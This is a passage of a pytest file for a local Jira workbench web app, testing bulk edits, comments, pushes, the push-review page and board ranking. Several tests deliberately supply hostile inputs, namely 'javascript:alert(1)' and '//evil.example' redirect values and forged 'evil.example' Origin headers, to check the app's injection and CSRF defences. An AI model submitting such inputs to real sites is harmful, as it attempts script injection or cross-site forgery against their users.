def test_post_bulk_fields_skips_read_only_project_items(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    write_project_registry(tmp_path, (ProjectSettings(key="SAT", read_only=True),))

    response = client.post(
        "/items/bulk-fields",
        data={"keys": ["SAT-1"], "bulk_field": "priority", "priority_value": "High"},
        follow_redirects=False,
    )

    assert response.status_code == 303
    assert "flash=Updated+0+item" in response.headers["location"]
    assert "skipped+%28read-only+project%29" in response.headers["location"]
    # A read-only project is blocked before ever writing a shadow at all --
    # no shadow.json exists here, same as a single-row edit would leave.
    assert load_shadow(tmp_path, "SAT-1") is None


def test_post_bulk_fields_skips_keys_that_are_not_synced_locally(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.post(
        "/items/bulk-fields",
        data={"keys": ["SAT-1", "SAT-999"], "bulk_field": "priority", "priority_value": "High"},
        follow_redirects=False,
    )

    assert response.status_code == 303
    assert "flash=Updated+1+item" in response.headers["location"]
    assert "skipped+%28not+synced%29" in response.headers["location"]
    assert load_shadow(tmp_path, "SAT-1")["fields"]["priority"] == {"name": "High"}


def test_post_bulk_fields_rejects_an_unsupported_field(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.post(
        "/items/bulk-fields",
        data={"keys": ["SAT-1"], "bulk_field": "summary"},
        follow_redirects=False,
    )

    assert response.status_code == 400


def test_post_bulk_fields_with_no_value_chosen_flashes_an_error_and_stages_nothing(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.post(
        "/items/bulk-fields",
        data={"keys": ["SAT-1"], "bulk_field": "priority", "priority_value": ""},
        follow_redirects=False,
    )

    assert response.status_code == 303
    assert "flash_kind=error" in response.headers["location"]
    assert load_shadow(tmp_path, "SAT-1") is None


def test_post_bulk_revert_deletes_the_shadow_for_every_selected_item(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    set_field(tmp_path, "SAT-1", "summary", "Edited")
    set_field(tmp_path, "SAT-2", "summary", "Also edited")

    response = client.post(
        "/items/bulk-revert",
        data={"keys": ["SAT-1", "SAT-2"]},
        follow_redirects=False,
    )

    assert response.status_code == 303
    assert "flash=Reverted+2+item" in response.headers["location"]
    assert load_shadow(tmp_path, "SAT-1") is None
    assert load_shadow(tmp_path, "SAT-2") is None


def test_post_bulk_revert_skips_keys_that_are_not_synced_locally(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    set_field(tmp_path, "SAT-1", "summary", "Edited")

    response = client.post(
        "/items/bulk-revert",
        data={"keys": ["SAT-1", "SAT-999"]},
        follow_redirects=False,
    )

    assert response.status_code == 303
    assert "flash=Reverted+1+item" in response.headers["location"]
    assert "skipped+%28not+synced%29" in response.headers["location"]
    assert load_shadow(tmp_path, "SAT-1") is None


def test_post_bulk_revert_leaves_an_unmodified_items_shadow_absent(tmp_path: Path) -> None:
    # Reverting an item with no shadow at all is a harmless no-op --
    # matches the single-item /items/{key}/revert route, and lets a bulk
    # selection mix modified and unmodified rows without special-casing.
    client = _synced_client(tmp_path)

    response = client.post("/items/bulk-revert", data={"keys": ["SAT-1"]}, follow_redirects=False)

    assert response.status_code == 303
    assert "flash=Reverted+1+item" in response.headers["location"]
    assert load_shadow(tmp_path, "SAT-1") is None


def test_post_item_comment_adds_a_new_local_comment(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.post("/items/SAT-1/comments", data={"body": "A new comment"}, follow_redirects=False)

    assert response.status_code == 303
    shadow = load_shadow(tmp_path, "SAT-1")
    assert shadow["comments"][0]["body"] == "A new comment"


def test_post_item_comment_rejects_empty_body(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.post("/items/SAT-1/comments", data={"body": "   "}, follow_redirects=False)

    assert response.status_code == 303
    assert "flash_kind=error" in response.headers["location"]
    assert load_shadow(tmp_path, "SAT-1") is None


def test_post_item_comment_delete_discards_a_local_new_comment(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    client.post("/items/SAT-1/comments", data={"body": "temp"}, follow_redirects=False)
    shadow = load_shadow(tmp_path, "SAT-1")
    comment_id = shadow["comments"][0]["id"]

    response = client.post(f"/items/SAT-1/comments/{comment_id}/delete", follow_redirects=False)

    assert response.status_code == 303
    assert "discarded" in response.headers["location"].lower()
    shadow = load_shadow(tmp_path, "SAT-1")
    assert shadow["comments"] == []


def test_post_item_comment_delete_then_undelete_a_synced_comment(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    # Written after sync -- sync_project's own comment fetch would
    # otherwise overwrite a pre-sync fixture file with whatever
    # FakeJiraClient returns for comments.
    write_json(
        tmp_path / "components/api-team/SAT-1/comments.json",
        {"comments": [{"id": "555", "body": "synced comment", "author": {"displayName": "Alex"}, "created": "2026-01-01"}]},
    )

    delete_response = client.post("/items/SAT-1/comments/555/delete", follow_redirects=False)
    assert delete_response.status_code == 303
    assert load_shadow(tmp_path, "SAT-1")["commentDeletes"] == ["555"]

    undelete_response = client.post("/items/SAT-1/comments/555/delete", follow_redirects=False)
    assert undelete_response.status_code == 303
    assert "555" not in load_shadow(tmp_path, "SAT-1").get("commentDeletes", [])


def test_post_item_comment_edit_updates_body(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    write_json(
        tmp_path / "components/api-team/SAT-1/comments.json",
        {"comments": [{"id": "555", "body": "original", "author": {"displayName": "Alex"}, "created": "2026-01-01"}]},
    )

    response = client.post("/items/SAT-1/comments/555/edit", data={"body": "updated"}, follow_redirects=False)

    assert response.status_code == 303
    assert load_shadow(tmp_path, "SAT-1")["commentEdits"]["555"] == "updated"


def test_post_item_revert_deletes_the_shadow(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    set_field(tmp_path, "SAT-1", "summary", "Edited")

    response = client.post("/items/SAT-1/revert", follow_redirects=False)

    assert response.status_code == 303
    assert load_shadow(tmp_path, "SAT-1") is None


def test_post_item_push_succeeds_and_clears_the_shadow(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    set_field(tmp_path, "SAT-1", "summary", "Edited via web")
    push_client = PushJiraClient(updated="2026-07-20T00:00:01.000+0000")
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: push_client)

    response = client.post("/items/SAT-1/push", follow_redirects=False)

    assert response.status_code == 303
    assert "pushed" in response.headers["location"].lower()
    assert load_shadow(tmp_path, "SAT-1") is None
    assert push_client.update_calls


def test_post_item_push_refuses_a_field_shadow_once_the_project_is_read_only(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # Regression (#53 review, #11): staged while writable, then marked read-only.
    client = _synced_client(tmp_path, _pushable_config())
    set_field(tmp_path, "SAT-1", "summary", "Edited via web")
    write_project_registry(tmp_path, (ProjectSettings(key="SAT", read_only=True),))
    push_client = PushJiraClient(updated="2026-07-20T00:00:01.000+0000")
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: push_client)

    response = client.post("/items/SAT-1/push", follow_redirects=False)

    assert response.status_code == 303
    assert "flash_kind=error" in response.headers["location"]
    assert push_client.update_calls == []
    assert load_shadow(tmp_path, "SAT-1")["fields"] == {"summary": "Edited via web"}


def test_post_item_push_without_jira_credentials_flashes_an_error(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    set_field(tmp_path, "SAT-1", "summary", "Edited")

    response = client.post("/items/SAT-1/push", follow_redirects=False)

    assert response.status_code == 303
    assert "flash_kind=error" in response.headers["location"]
    assert load_shadow(tmp_path, "SAT-1") is not None


def test_diff_display_value_normalizes_every_shape_a_field_value_takes() -> None:
    # Both Jira's own raw JSON shapes ({"name": ...}, {"value": ...},
    # {"key": ...} for parent, lists of dicts for fixVersions/components)
    # and a shadow's already-encoded edit (view.py's encode_edit_value:
    # plain strings, or lists of plain strings for labels) must render as
    # the same kind of plain display string.
    assert _diff_display_value(None) == "(none)"
    assert _diff_display_value("") == "(none)"
    assert _diff_display_value("Open") == "Open"
    assert _diff_display_value({"name": "High"}) == "High"
    assert _diff_display_value({"value": "helm-chart"}) == "helm-chart"
    assert _diff_display_value({"key": "SAT-100"}) == "SAT-100"
    assert _diff_display_value({}) == "(none)"
    assert _diff_display_value([]) == "(none)"
    assert _diff_display_value(["urgent", "bug"]) == "urgent, bug"
    assert _diff_display_value([{"name": "3.4.0"}, {"name": "3.5.0"}]) == "3.4.0, 3.5.0"


def test_push_review_page_shows_a_diff_per_modified_issue(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    set_field(tmp_path, "SAT-1", "summary", "Edited summary")

    response = client.get("/items/push-review")

    assert response.status_code == 200
    assert "1 locally modified issue" in response.text
    # The key alone doesn't say what the issue is about -- the header
    # shows key + summary (here, the shadow-merged/new summary, since
    # summary is itself the field being changed).
    assert "<summary>SAT-1 — Edited summary</summary>" in response.text
    assert 'action="/items/push-all"' in response.text


def test_push_review_page_push_button_shows_a_pending_state_on_submit(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    set_field(tmp_path, "SAT-1", "summary", "Edited summary")

    response = client.get("/items/push-review")

    push_start = response.text.index('action="/items/push-all"')
    push_form = response.text[push_start : push_start + 400]
    assert "jiraWbPending(this" in push_form
    assert "function jiraWbPending(" in response.text


def test_push_review_page_diff_is_human_friendly_not_a_unified_diff(tmp_path: Path) -> None:
    # The old rendering (shadow.py's render_diff, still used by the Detail
    # page's own "Local diff" and the CLI) is a unified diff of pretty-
    # printed JSON -- not what a browser reader wants to parse for a
    # one-word field change.
    client = _synced_client(tmp_path)
    set_field(tmp_path, "SAT-1", "summary", "New summary text")

    response = client.get("/items/push-review")

    assert "---" not in response.text
    assert "+++" not in response.text
    assert "@@" not in response.text
    assert 'class="diff-table"' in response.text
    assert "<th>Summary</th>" in response.text
    assert 'class="diff-before"' in response.text
    assert 'class="diff-after">New summary text</td>' in response.text


def test_push_review_page_diff_columns_align_the_same_across_every_issue(tmp_path: Path) -> None:
    # Each modified issue gets its own separate diff table -- without a
    # fixed layout + explicit column widths, the browser sizes each one's
    # columns from only its own content, so "Before"/"After" would land at
    # a different x position per issue depending on how long that one
    # issue's own values happen to be.
    client = _synced_client(tmp_path)

    response = client.get("/items/push-review")

    assert "table-layout: fixed" in response.text
    assert "diff-table th:first-child" in response.text


def test_push_review_page_shows_the_original_value_as_before(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    set_field(tmp_path, "SAT-1", "priority", "Low")

    response = client.get("/items/push-review")

    diff_start = response.text.index('<summary>SAT-1 — Summary for SAT-1</summary>')
    diff_section = response.text[diff_start : diff_start + 800]
    assert "<th>Priority</th>" in diff_section
    assert 'class="diff-before">Medium</td>' in diff_section
    assert 'class="diff-after">Low</td>' in diff_section


def test_push_review_page_labels_a_custom_component_field_as_component(tmp_path: Path) -> None:
    # "customfield_10071" (SAT's configured component field, see
    # _synced_client) has no display name of its own without a live
    # createmeta/editmeta fetch -- it should still read as "Component",
    # not the raw field id.
    client = _synced_client(tmp_path)
    set_field(tmp_path, "SAT-1", "customfield_10071", "helm-chart")

    response = client.get("/items/push-review")

    diff_start = response.text.index("<summary>SAT-1 — Summary for SAT-1</summary>")
    diff_section = response.text[diff_start : diff_start + 500]
    assert "<th>Component</th>" in diff_section
    assert "customfield_10071" not in diff_section


def test_push_review_page_shows_comments_and_resolution_as_plain_text(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    add_comment(tmp_path, "SAT-1", "A staged comment")
    _mark_status_observed_as_done(tmp_path, "SAT-1", "Done")
    set_field(tmp_path, "SAT-1", "status", "Done")
    set_status_change(tmp_path, "SAT-1", resolution="Fixed")

    response = client.get("/items/push-review")

    diff_start = response.text.index('<summary>SAT-1 — Summary for SAT-1</summary>')
    diff_section = response.text[diff_start : diff_start + 1500]
    assert "<strong>Comments:</strong>" in diff_section
    assert "New comment: A staged comment" in diff_section
    assert "<strong>Resolution:</strong> Fixed" in diff_section


def test_push_review_page_shows_staged_links(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    add_link(tmp_path, "SAT-1", "Duplicate", "SAT-2")
    add_link(tmp_path, "SAT-1", "Blocks", "SAT-3", direction="inward")

    response = client.get("/items/push-review")

    diff_start = response.text.index("<summary>SAT-1 — Summary for SAT-1</summary>")
    diff_section = response.text[diff_start : diff_start + 1500]
    assert "<strong>Links:</strong>" in diff_section
    assert 'New link: SAT-1 Duplicate &rarr; <a href="/items/SAT-2">SAT-2</a> &mdash; Summary for SAT-2' in diff_section
    # SAT-3 isn't synced in this fixture: the link still renders, just without a title.
    assert 'New link: <a href="/items/SAT-3">SAT-3</a> Blocks &rarr; SAT-1</li>' in diff_section


def test_push_review_page_with_nothing_modified(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/items/push-review")

    assert response.status_code == 200
    assert "Nothing to push" in response.text
    assert 'action="/items/push-all"' not in response.text


def test_push_review_page_back_link_uses_return_to(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    set_field(tmp_path, "SAT-1", "summary", "Edited")

    response = client.get("/items/push-review", params={"return_to": "/?project=SAT"})

    assert 'href="/?project=SAT"' in response.text
    assert 'name="return_to" value="/?project=SAT"' in response.text


@pytest.mark.parametrize(
    "return_to",
    ["javascript:alert(1)", "data:text/html,x", "//evil.example", "/\\evil.example", " javascript:alert(1)"],
)
def test_push_review_page_back_link_ignores_a_non_local_return_to(tmp_path: Path, return_to: str) -> None:
    # The "Back to items" href is request-supplied; a scheme or a
    # protocol-relative URL there would run script / leave the origin on
    # click, so only a local path is honoured.
    client = _synced_client(tmp_path)
    set_field(tmp_path, "SAT-1", "summary", "Edited")

    response = client.get("/items/push-review", params={"return_to": return_to})

    assert '<a href="/">Back to items</a>' in response.text
    assert 'name="return_to" value="/"' in response.text
    assert "evil.example" not in response.text
    assert "javascript:" not in response.text
    assert "data:text" not in response.text


def test_post_push_all_modified_pushes_every_shadow_and_clears_them(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    set_field(tmp_path, "SAT-1", "summary", "Edited one")
    set_field(tmp_path, "SAT-2", "summary", "Edited two")
    push_client = PushJiraClient(
        updated={"SAT-1": "2026-07-20T00:00:01.000+0000", "SAT-2": "2026-07-20T00:00:02.000+0000"}
    )
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: push_client)

    response = client.post("/items/push-all", data={"return_to": "/"}, follow_redirects=False)

    assert response.status_code == 303
    location = response.headers["location"]
    assert location.startswith("/?")
    assert "2+pushed" in location
    assert load_shadow(tmp_path, "SAT-1") is None
    assert load_shadow(tmp_path, "SAT-2") is None


def test_post_push_all_modified_with_nothing_staged(tmp_path: Path) -> None:
    client = _synced_client(tmp_path, _pushable_config())

    response = client.post("/items/push-all", data={"return_to": "/"}, follow_redirects=False)

    assert response.status_code == 303
    location = response.headers["location"]
    assert "Nothing+to+push" in location
    assert "flash_kind=success" in location


def test_post_push_all_modified_without_return_to_goes_to_the_list(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    set_field(tmp_path, "SAT-1", "summary", "Edited")
    push_client = PushJiraClient(updated="2026-07-20T00:00:01.000+0000")
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: push_client)

    response = client.post("/items/push-all", follow_redirects=False)

    assert response.headers["location"].startswith("/?")


def test_read_only_project_hides_field_edit_forms_but_keeps_comments_and_push(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    write_project_registry(tmp_path, (ProjectSettings(key="SAT", read_only=True),))
    # Comments are always allowed even in a read-only project, and having
    # one queued is what gives Push something to do -- otherwise it's
    # correctly hidden (no shadow at all).
    add_comment(tmp_path, "SAT-1", "still allowed")

    response = client.get("/items/SAT-1")

    assert "read-only" in response.text.lower()
    assert 'action="/items/SAT-1/fields"' not in response.text
    assert 'action="/items/SAT-1/comments"' in response.text
    assert 'action="/items/SAT-1/push"' in response.text


def test_read_only_project_blocks_field_edit_via_post_but_allows_comments(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    write_project_registry(tmp_path, (ProjectSettings(key="SAT", read_only=True),))

    field_response = client.post(
        "/items/SAT-1/fields", data={"field": "summary", "value": "nope"}, follow_redirects=False
    )
    comment_response = client.post("/items/SAT-1/comments", data={"body": "still allowed"}, follow_redirects=False)

    assert "flash_kind=error" in field_response.headers["location"]
    assert "read-only" in field_response.headers["location"].lower()
    assert "flash_kind=error" not in comment_response.headers["location"]


def test_write_route_rejects_mismatched_origin(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.post(
        "/items/SAT-1/revert",
        headers={"Origin": "http://evil.example"},
        follow_redirects=False,
    )

    assert response.status_code == 403


def test_write_route_allows_same_origin_referer(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.post(
        "/items/SAT-1/revert",
        headers={"Referer": "http://testserver/items/SAT-1"},
        follow_redirects=False,
    )

    assert response.status_code == 303


@pytest.mark.parametrize(
    "origin",
    ["http://testserver:3000", "https://testserver", "https://testserver:8443", "null", "not a url"],
)
def test_write_route_rejects_other_port_scheme_or_opaque_origin(tmp_path: Path, origin: str) -> None:
    # Same hostname is not same origin: a page on another local port or
    # scheme, or an opaque ``Origin: null``, must not pass the check.
    client = _synced_client(tmp_path)

    response = client.post(
        "/items/SAT-1/revert",
        headers={"Origin": origin},
        follow_redirects=False,
    )

    assert response.status_code == 403


@pytest.mark.parametrize("origin", ["http://testserver", "http://testserver:80", "HTTP://TestServer"])
def test_write_route_allows_exact_same_origin(tmp_path: Path, origin: str) -> None:
    client = _synced_client(tmp_path)

    response = client.post(
        "/items/SAT-1/revert",
        headers={"Origin": origin},
        follow_redirects=False,
    )

    assert response.status_code == 303


def test_write_route_allows_requests_without_origin_or_referer(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.post("/items/SAT-1/revert", follow_redirects=False)

    assert response.status_code == 303


def test_post_item_field_not_synced_returns_404(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.post("/items/SAT-999/fields", data={"field": "summary", "value": "x"})

    assert response.status_code == 404


class CreateIssueJiraClient(PushJiraClient):
    def __init__(self, create_fields_by_type: dict[str, dict[str, object]], new_key: str = "SAT-999") -> None:
        super().__init__(updated="irrelevant")
        self.create_fields_by_type = create_fields_by_type
        self.new_key = new_key
        self.created_fields: dict[str, object] | None = None
        self.createmeta_calls = 0

    def issue_createmeta(self, project: str) -> dict[str, object]:
        self.createmeta_calls += 1
        return {
            "projects": [
                {
                    "issuetypes": [
                        {"name": name, "fields": fields} for name, fields in self.create_fields_by_type.items()
                    ]
                }
            ]
        }

    def issue_create(self, fields: dict[str, object]) -> dict[str, object]:
        self.created_fields = fields
        return {"key": self.new_key}

    def myself(self) -> dict[str, object]:
        return {"accountId": "acc-1", "displayName": "Serge Colle"}


class AgileCreateJiraClient(CreateIssueJiraClient):
    """Adds the Agile board/move surface refresh_boards_api and
    move_issue_to_backlog/board need, on top of CreateIssueJiraClient's
    existing plain-create support -- for testing the scoped "create
    directly into a section" flow end to end."""

    def __init__(self, *args: object, fail_move: bool = False, **kwargs: object) -> None:
        super().__init__(*args, **kwargs)  # type: ignore[arg-type]
        self.fail_move = fail_move
        self.move_calls: list[tuple[object, ...]] = []

    def get_all_agile_boards(self, project_key: str | None = None) -> dict[str, object]:
        return {"values": [{"id": 32, "name": "SAT board", "type": "simple"}]}

    def get_agile_board_configuration(self, board_id: object) -> dict[str, object]:
        return {"filter": {"id": "10089"}}

    def get(self, path: str, params: dict[str, object] | None = None) -> dict[str, object]:
        if path == "rest/api/2/filter/10089":
            return {"jql": "project = SAT"}
        if path in ("rest/agile/1.0/board/32/backlog", "rest/agile/1.0/board/32/issue"):
            return {"total": 0, "issues": []}
        raise AssertionError(f"unexpected get() path in test: {path}")

    def get_agile_resource_url(self, resource: str) -> str:
        return f"rest/agile/1.0/{resource}"

    def post(self, path: str, json: dict | None = None) -> None:
        self.move_calls.append(("board", path, json))
        if self.fail_move:
            raise RuntimeError("simulated move failure")


def _write_scoped_board_cache(tmp_path: Path) -> None:
    write_json(
        tmp_path / "meta/SAT/boards.json",
        {"project": "SAT", "boards": [{"id": 32, "name": "SAT board", "backlogKeys": [], "boardKeys": []}]},
    )


def test_post_new_issue_moves_a_scoped_create_into_the_backlog(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    _write_scoped_board_cache(tmp_path)
    create_client = AgileCreateJiraClient({"Task": {"summary": {}, "description": {}}}, new_key="SAT-999")
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: create_client)

    response = client.post(
        "/items/new",
        data={
            "project": "SAT",
            "type": "Task",
            "summary": "A new task",
            "description": "Some details",
            "board": "SAT board",
            "target_scope": "backlog",
        },
        follow_redirects=False,
    )

    assert response.status_code == 303
    # Board-scoped backlog move; Jira's global backlog operation would also strip sprints elsewhere.
    assert create_client.move_calls == [("board", "rest/agile/1.0/backlog/32/issue", {"issues": ["SAT-999"]})]
    assert "flash_kind=error" not in response.headers["location"]


def test_post_new_issue_moves_a_scoped_create_onto_the_board(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    _write_scoped_board_cache(tmp_path)
    create_client = AgileCreateJiraClient({"Task": {"summary": {}, "description": {}}}, new_key="SAT-999")
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: create_client)

    response = client.post(
        "/items/new",
        data={
            "project": "SAT",
            "type": "Task",
            "summary": "A new task",
            "description": "Some details",
            "board": "SAT board",
            "target_scope": "active",
        },
        follow_redirects=False,
    )

    assert response.status_code == 303
    assert create_client.move_calls == [("board", "rest/agile/1.0/board/32/issue", {"issues": ["SAT-999"]})]


def test_post_new_issue_surfaces_a_warning_when_the_scoped_move_fails(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    _write_scoped_board_cache(tmp_path)
    create_client = AgileCreateJiraClient(
        {"Task": {"summary": {}, "description": {}}}, new_key="SAT-999", fail_move=True
    )
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: create_client)

    response = client.post(
        "/items/new",
        data={
            "project": "SAT",
            "type": "Task",
            "summary": "A new task",
            "description": "Some details",
            "board": "SAT board",
            "target_scope": "backlog",
        },
        follow_redirects=False,
    )

    # The issue was still created -- a failed scope move is a warning, not
    # a failed create, and lands on the issue's own Detail page (no
    # return_to was given in this request) with a clickable warning.
    assert response.status_code == 303
    location = response.headers["location"]
    assert location.startswith("/items/SAT-999")
    assert "flash_kind=warning" in location


def test_new_issue_page_shows_scoped_create_notice(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    create_client = CreateIssueJiraClient({"Task": {"summary": {}, "description": {}}})
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: create_client)

    response = client.get(
        "/items/new", params={"project": "SAT", "board": "SAT board", "target_scope": "backlog"}
    )

    assert response.status_code == 200
    assert "Will be created in: Backlog of SAT board" in response.text
    assert 'name="board" value="SAT board"' in response.text
    assert 'name="target_scope" value="backlog"' in response.text


class BoardPositionJiraClient(PushJiraClient):
    """Fake for POST /items/{key}/board-position -- the move/rank surface
    plus get_all_fields (rank field id discovery)."""

    def __init__(self, *, rank_field: bool = True) -> None:
        super().__init__(updated="irrelevant")
        self.move_calls: list[tuple[object, ...]] = []
        self.rank_calls: list[tuple[object, ...]] = []
        self.rank_field = rank_field

    def get_agile_resource_url(self, resource: str) -> str:
        return f"rest/agile/1.0/{resource}"

    def post(self, path: str, json: dict | None = None) -> None:
        self.move_calls.append(("board", path, json))

    def update_rank(self, issues_to_rank: list, rank_before: str, customfield_number: str) -> None:
        self.rank_calls.append((tuple(issues_to_rank), rank_before, customfield_number))

    def put(self, path: str, data: dict | None = None) -> None:
        self.rank_calls.append(("put", path, data))

    def get_all_fields(self) -> list[dict[str, str]]:
        return [{"id": "customfield_10019", "name": "Rank"}] if self.rank_field else []


def _write_position_board_cache(tmp_path: Path, *, backlog_keys=None, board_keys=None) -> None:
    write_json(
        tmp_path / "meta/SAT/boards.json",
        {
            "project": "SAT",
            "boards": [
                {
                    "id": 32,
                    "name": "SAT board",
                    "backlogKeys": backlog_keys or [],
                    "boardKeys": board_keys or [],
                }
            ],
        },
    )


def test_post_item_board_position_moves_to_the_selected_boards_backlog_only(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # Jira's global POST backlog/issue removes the issue from every future and active sprint;
    # dropping it into one board's backlog must use that board's backlog/{boardId}/issue.
    client = _synced_client(tmp_path, _pushable_config())
    _write_position_board_cache(tmp_path, board_keys=["SAT-1"])
    fake = BoardPositionJiraClient(rank_field=False)
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: fake)

    response = client.post(
        "/items/SAT-1/board-position",
        data={"project": "SAT", "board": "SAT board", "target_scope": "backlog"},
    )

    assert response.json() == {"ok": True}
    assert fake.move_calls == [("board", "rest/agile/1.0/backlog/32/issue", {"issues": ["SAT-1"]})]


def test_post_item_board_position_ranks_after_when_dropped_below_a_row(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # Dropping below the last row of a section has no row to rank before. The drop must still reach
    # Jira as a rank-after; reordering only the local cache snapped back on the next board refresh.
    client = _synced_client(tmp_path, _pushable_config())
    _write_position_board_cache(tmp_path, board_keys=["SAT-2", "SAT-1", "SAT-3"])
    fake = BoardPositionJiraClient()
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: fake)

    response = client.post(
        "/items/SAT-1/board-position",
        data={"project": "SAT", "board": "SAT board", "target_scope": "active", "after_key": "SAT-3"},
    )

    assert response.json() == {"ok": True}
    assert fake.move_calls == []
    assert fake.rank_calls == [
        (
            "put",
            "rest/agile/1.0/issue/rank",
            {"issues": ["SAT-1"], "rankAfterIssue": "SAT-3", "rankCustomFieldId": 10019},
        )
    ]
    board = read_json(tmp_path / "meta/SAT/boards.json")["boards"][0]
    assert board["boardKeys"] == ["SAT-2", "SAT-3", "SAT-1"]


def test_post_item_board_position_after_key_inserts_after_that_row_locally(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    _write_position_board_cache(tmp_path, board_keys=["SAT-1", "SAT-2", "SAT-3"])
    fake = BoardPositionJiraClient()
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: fake)

    client.post(
        "/items/SAT-1/board-position",
        data={"project": "SAT", "board": "SAT board", "target_scope": "active", "after_key": "SAT-2"},
    )

    board = read_json(tmp_path / "meta/SAT/boards.json")["boards"][0]
    assert board["boardKeys"] == ["SAT-2", "SAT-1", "SAT-3"]


def test_post_item_board_position_moves_scope_and_ranks(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    _write_position_board_cache(tmp_path, backlog_keys=["SAT-1"], board_keys=["SAT-2"])
    fake = BoardPositionJiraClient()
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: fake)

    response = client.post(
        "/items/SAT-1/board-position",
        data={"project": "SAT", "board": "SAT board", "target_scope": "active", "before_key": "SAT-2"},
    )

    assert response.status_code == 200
    assert response.json() == {"ok": True}
    assert fake.move_calls == [("board", "rest/agile/1.0/board/32/issue", {"issues": ["SAT-1"]})]
    assert fake.rank_calls == [(("SAT-1",), "SAT-2", 10019)]

    cache = read_json(tmp_path / "meta/SAT/boards.json")
    board = cache["boards"][0]
    assert board["backlogKeys"] == []
    assert board["boardKeys"] == ["SAT-1", "SAT-2"]


def test_post_item_board_position_records_a_successful_move_when_ranking_fails(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # Jira has already moved the issue when the rank step raises; the cache
    # must follow the move, or the page reload shows it in its old section
    # until the next board metadata refresh.
    class RankFailsJiraClient(BoardPositionJiraClient):
        def update_rank(self, issues_to_rank: list, rank_before: str, customfield_number: str) -> None:
            raise RuntimeError("rank boom")

    client = _synced_client(tmp_path, _pushable_config())
    _write_position_board_cache(tmp_path, backlog_keys=["SAT-1"], board_keys=["SAT-2"])
    fake = RankFailsJiraClient()
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: fake)

    response = client.post(
        "/items/SAT-1/board-position",
        data={"project": "SAT", "board": "SAT board", "target_scope": "active", "before_key": "SAT-2"},
    )

    body = response.json()
    assert body["ok"] is False
    assert "rank" in body["error"]
    assert "rank boom" in body["error"]
    assert "moved" in body["error"]
    assert fake.move_calls == [("board", "rest/agile/1.0/board/32/issue", {"issues": ["SAT-1"]})]
    board = read_json(tmp_path / "meta/SAT/boards.json")["boards"][0]
    assert board["backlogKeys"] == []
    assert "SAT-1" in board["boardKeys"]


def test_post_item_board_position_rank_only_when_scope_unchanged(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    _write_position_board_cache(tmp_path, board_keys=["SAT-2", "SAT-1"])
    fake = BoardPositionJiraClient()
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: fake)

    response = client.post(
        "/items/SAT-1/board-position",
        data={"project": "SAT", "board": "SAT board", "target_scope": "active", "before_key": "SAT-2"},
    )

    assert response.status_code == 200
    assert response.json() == {"ok": True}
    # Already "active" (present in boardKeys, absent from backlogKeys) --
    # no move call, only a rank call.
    assert fake.move_calls == []
    assert fake.rank_calls == [(("SAT-1",), "SAT-2", 10019)]


def test_post_item_board_position_returns_error_json_when_board_not_found(
